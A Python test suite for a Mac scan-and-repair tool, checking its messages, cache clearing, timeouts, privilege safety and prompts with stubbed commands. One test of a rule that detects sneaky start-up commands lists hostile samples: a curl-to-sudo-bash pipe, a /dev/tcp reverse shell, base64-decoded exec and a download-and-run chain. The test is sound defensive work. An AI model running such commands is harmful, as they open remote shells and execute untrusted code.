#!/usr/bin/env python3
"""Mac check, round two: it answers clearly, asks where a person can see it, and never downloads, freezes or overclaims.
python3 tests/test_round2_mac_check.py    Runs the real scripts on Linux with stand-ins for the Mac-only commands."""
import json, os, pty, re, select, shutil, subprocess, sys, tempfile, time, unittest
from pathlib import Path
sys.dont_write_bytecode = True; sys.path.insert(0, str(Path(__file__).resolve().parent))
import test_audit_mac as A
SF = A.SF; MAC = SF / "Mac - Scan and Fix.command"
# the words that make the app's page show a line as a problem (gui.html, line()): the last line must not trip them
PAGE = re.compile(r"FOUND:|keeps crashing|WARNING|ALERT|incomplete|still differ|under-voltage|no internet|could not unlock|has errors|errors remain", re.I)

class Check(unittest.TestCase):
    stub, clam, agent = A.Scan.stub, A.Scan.clam, A.Scan.agent
    def setUp(self):
        A.Scan.setUp(self); self.says("Scam check: nothing suspicious found.")
        self.stub("tmutil", '[ "$1" = destinationinfo ] && echo "ID : X"'); self.stub("csrutil", 'echo "System Integrity Protection status: enabled."')
    def says(self, scam): self.stub("python3", f'case "$*" in *extra-sigs*) exit 0;; *scamcheck*) cat <<"E"\n{scam}\nE\nexit 0;; esac; exec {sys.executable} "$@"')
    def scan(self, mode="scan", **env):
        r = subprocess.run(["bash", str(self.stick / "ScanAndFix/scan.sh")], env={"PATH": f"{self.b}:/usr/bin:/bin", "HOME": str(self.home), "MODE": mode, "LC_ALL": "C.UTF-8", **env},
                           capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=60, start_new_session=True)
        self.last = r.stdout.rstrip().splitlines()[-1]; self.assertTrue(self.last.startswith("Result: "), r.stdout); self.assertNotRegex(self.last, PAGE); return r.stdout
    def edit(self, old, new): s = self.stick / "ScanAndFix/scan.sh"; t = s.read_text(); self.assertIn(old, t); s.write_text(t.replace(old, new))
    def scanned(self): return [l for l in self.calls.read_text().splitlines() if l.startswith("clamscan --database")][-1]

    def test_a_healthy_mac_gets_a_plain_all_clear(self):
        t = self.home / "tools"; t.mkdir(); (t / "sync").write_text("x"); self.agent("me.sync", str(t / "sync")); (self.home / ".odd").write_text("x")
        off = self.home / "Off.app"; off.mkdir()
        self.stub("sfltool", f"cat <<'E'\n #1:\n  Type: login item (0x4)\n  Disposition: [disabled, allowed, notified] (0xa)\n  URL: file://{off}/\nE")
        o = self.scan(); self.assertEqual(self.last, "Result: all good. Nothing here needs your attention."); self.assertNotIn("Off (login item)", o); self.assertLess(len(o.splitlines()), 70)
        self.assertEqual([l for l in o.splitlines() if PAGE.search(l)], [])       # and the app has nothing to show as a problem
        c = self.scanned(); self.assertIn(str(t / "sync"), c); self.assertIn(str(self.home / ".odd"), c)      # a check looks at the programs that start by themselves too
        self.assertIn("/Reports/" + re.sub(r"[^A-Za-z0-9._-]", "_", os.uname().nodename.split(".")[0]) + "-", o)   # the name the app's front page looks for
    def test_the_most_urgent_thing_comes_last_and_once(self):
        self.stub("diskutil", 'echo "   SMART Status: Failing"'); self.stub("tmutil", 'echo "No destinations configured."')
        self.says("[Scam check] Hosts file\n  WARNING: the hosts file sends a.b away\n\nScam check: 1 thing to look at. Next: press Fix.")
        o = self.scan(); self.assertIn("3 things need your attention", self.last); self.assertIn("copy your files to another drive", self.last); self.assertNotIn("Scam check: 1", o)
        self.stub("diskutil"); self.stub("ping", "exit 1"); self.scan(); self.assertIn("Do this first: get the internet back", self.last); self.stub("ping")
        self.scan(); self.assertIn("2 things need your attention. Do this first: press Fix.", self.last)
        self.says("[Scam check] Hosts file\n  WARNING: the hosts file sends a.b away\n  12:00:00 FIXED removed it\n\nScam check: what it found is put right.")
        self.scan("auto"); self.assertIn("1 thing put right. 1 thing needs your attention. Do this: plug in a spare drive", self.last)
    def test_caches_are_only_cleared_when_space_is_short_and_never_edit_history(self):
        c = self.home / "Library/Caches"; (c / "JetBrains/IDEA/LocalHistory").mkdir(parents=True); (c / "Big").mkdir(); (c / "com.apple.a").mkdir()
        self.stub("du", 'case "$*" in *Caches*) [ -d "$2/Big" ] && echo "9000000 x" || echo "10 x";; esac')
        self.scan("auto"); self.assertTrue((c / "Big").exists())
        self.stub("df", 'echo H; echo "/dev/x 2000000000 1 12000000 99% /"'); o = self.scan("auto")
        self.assertFalse((c / "Big").exists()); self.assertTrue((c / "JetBrains/IDEA/LocalHistory").exists()); self.assertTrue((c / "com.apple.a").exists()); self.assertIn("FIXED cleared the apps' temporary files", o)
    def test_a_desktop_kept_in_the_cloud_is_never_opened_whole(self):
        d = self.home / "Library/CloudStorage/OneDrive/Desktop"; d.mkdir(parents=True); (d / "local.txt").write_text("x"); (self.home / "Desktop").rmdir(); (self.home / "Desktop").symlink_to(d)
        self.stub("find", f'case "$*" in *Desktop*-quit*) exit 0;; *Desktop*dataless*) echo "{self.home}/Desktop/local.txt"; exit;; *Downloads*dataless*) exec sleep 30;; esac; exec /usr/bin/find "$@"')
        self.edit("limit 60 find", "limit 1 find"); self.edit("limit 120 find", "limit 1 find")
        self.clam('for a in "$@"; do case "$a" in --file-list=*) cp "${a#*=}" "' + str(self.t) + '/list";; esac; done; exit 0')
        o = self.scan(); got = (self.t / "list").read_text().splitlines(); self.assertIn(f"{self.home}/Desktop/local.txt", got)
        self.assertNotIn(f"{self.home}/Desktop", got); self.assertNotIn(f"{self.home}/Downloads", got)       # it could not tell in time: careful, and said so
        self.assertIn("~/Downloads: only partly scanned", o); self.assertIn("nothing wrong in what could be checked. Not checked: all of Downloads", self.last)
    def test_a_scan_has_an_end_and_is_not_started_when_memory_is_short(self):
        self.edit("MINS * 60", "MINS * 1"); self.edit("sleep 5 ", "sleep .3 "); self.edit('"$t" = 60 ]', '"$t" = 5 ]'); self.clam("exec sleep 30"); t = time.time()
        o = self.scan(UNBRICK_SCAN_MINUTES="3"); self.assertLess(time.time() - t, 25); self.assertIn("still scanning: 1 minute so far", o)
        self.assertIn("stopped after 3 minutes", o); self.assertNotIn("nothing found", o); self.assertIn("Not checked: some files for viruses", self.last)
        self.stub("sysctl", 'case "$*" in *memsize*) echo 8589934592;; *memorystatus_level*) echo 12;; esac'); self.calls.write_text("")
        self.assertIn("short of free memory", self.scan()); self.assertNotIn("--database", self.calls.read_text()); self.assertIn("Not checked: viruses", self.last)
    def test_admin_rights_never_run_a_python_others_can_change(self):
        h = self.home / "homebrew"; h.mkdir(); (self.b / "python3").unlink(); self.stub("python3", "exit 0", h); self.stub("xcode-select", "exit 2")
        o = self.scan(PATH=f"{h}:{self.b}:/usr/bin:/bin"); self.assertNotIn("python3 ", self.calls.read_text()); self.assertIn("Not checked: website pop-ups, scams", self.last)
        other = self.t / "other"; (other / "Downloads").mkdir(parents=True); self.scan(PATH=f"{h}:{self.b}:/usr/bin:/bin", UNBRICK_HOME=str(other)); self.assertIn(f"{other}/Downloads", self.scanned())
    def test_questions_are_asked_where_the_person_can_see_them(self):
        v = self.home / "Downloads/bad.dmg"; v.write_text("x"); self.clam(f'echo "{v}: Test FOUND"; exit 1'); out = b""
        pid, fd = pty.fork()
        if pid == 0: os.execve("/bin/bash", ["bash", str(self.stick / "ScanAndFix/scan.sh")], {"PATH": f"{self.b}:/usr/bin:/bin", "HOME": str(self.home), "MODE": "ask", "LC_ALL": "C.UTF-8"})
        end = time.time() + 25; seen = 0
        while time.time() < end:
            if select.select([fd], [], [], .5)[0]:
                try: d = os.read(fd, 4096)
                except OSError: break
                if not d: break
                out += d
                if re.search(rb"(\[y/N\] |to close )$", out) and len(out) > seen: seen = len(out); os.write(fd, b"y\n" if b"Delete the original" in out[-60:] else b"n\n")
        os.close(fd); os.waitpid(pid, 0); o = out.decode(); self.assertIn("Delete the original now? [y/N]", o); self.assertFalse(v.exists(), o); self.assertIn("1 file looks like a virus, and it is locked away", o)

class Rules(unittest.TestCase):
    def test_start_up_commands_that_hide_what_they_run(self):
        rule = next(l for l in MAC.read_text().splitlines() if l.startswith("SNEAKY=")); bad = lambda c: subprocess.run(["bash", "-c", rule + '; grep -qE "$SNEAKY"'], input=c, text=True).returncode == 0
        for c in ("sh -c curl http://x | sudo bash", "bash -c bash -i >& /dev/tcp/1.2.3.4/443 0>&1", "python3 -c import base64;exec(base64.b64decode('aa'))", "sh -c curl -o /tmp/a http://x; chmod +x /tmp/a; /tmp/a"): self.assertTrue(bad(c), c)
        for c in ("bash -c curl -fsS https://hc-ping.com/abc > /dev/null", "sh -c curl -s https://x | python3 -m json.tool", "bash -c cd ~/code && ./sync.sh >> /tmp/sync.log 2>&1"): self.assertFalse(bad(c), c)
    def test_nothing_newer_than_the_bash_macs_ship(self):
        for f in ("Mac - Scan and Fix.command", "prepare-mac.sh", "revive-mac.sh"):
            for n, l in enumerate((SF / f).read_text().splitlines(), 1): self.assertNotRegex(l, r"\bmapfile\b|\breadarray\b|declare -A|\$\{\w+(\^|,,)|&>>|\|&|;;&|\bwait -n\b", f"{f}:{n}")
    def test_prepare_ends_by_saying_what_is_missing(self):
        t = Path(tempfile.mkdtemp()); self.addCleanup(shutil.rmtree, t, True); b = t / "b"; h = t / "h"; (t / "s/ScanAndFix").mkdir(parents=True); b.mkdir(); h.mkdir(); shutil.copy(SF / "prepare-mac.sh", t / "s/ScanAndFix")
        for n, x in {"dscl": "", "codesign": "", "pkgutil": "", "sfltool": "", "curl": "exit 1", "xcode-select": "exit 2", "python3": "exit 0", "id": 'case "$1" in -u) echo 0;; *) echo me;; esac'}.items(): (b / n).write_text(f"#!/bin/bash\n{x}\n"); (b / n).chmod(0o755)
        go = lambda: subprocess.run(["bash", str(t / "s/ScanAndFix/prepare-mac.sh")], env={"PATH": f"{b}:/usr/bin:/bin", "HOME": str(h)}, capture_output=True, text=True, timeout=30).stdout.strip().splitlines()[-1]
        self.assertIn("Result: this Mac is prepared, except for the virus definitions.", go())

if __name__ == "__main__": unittest.main()
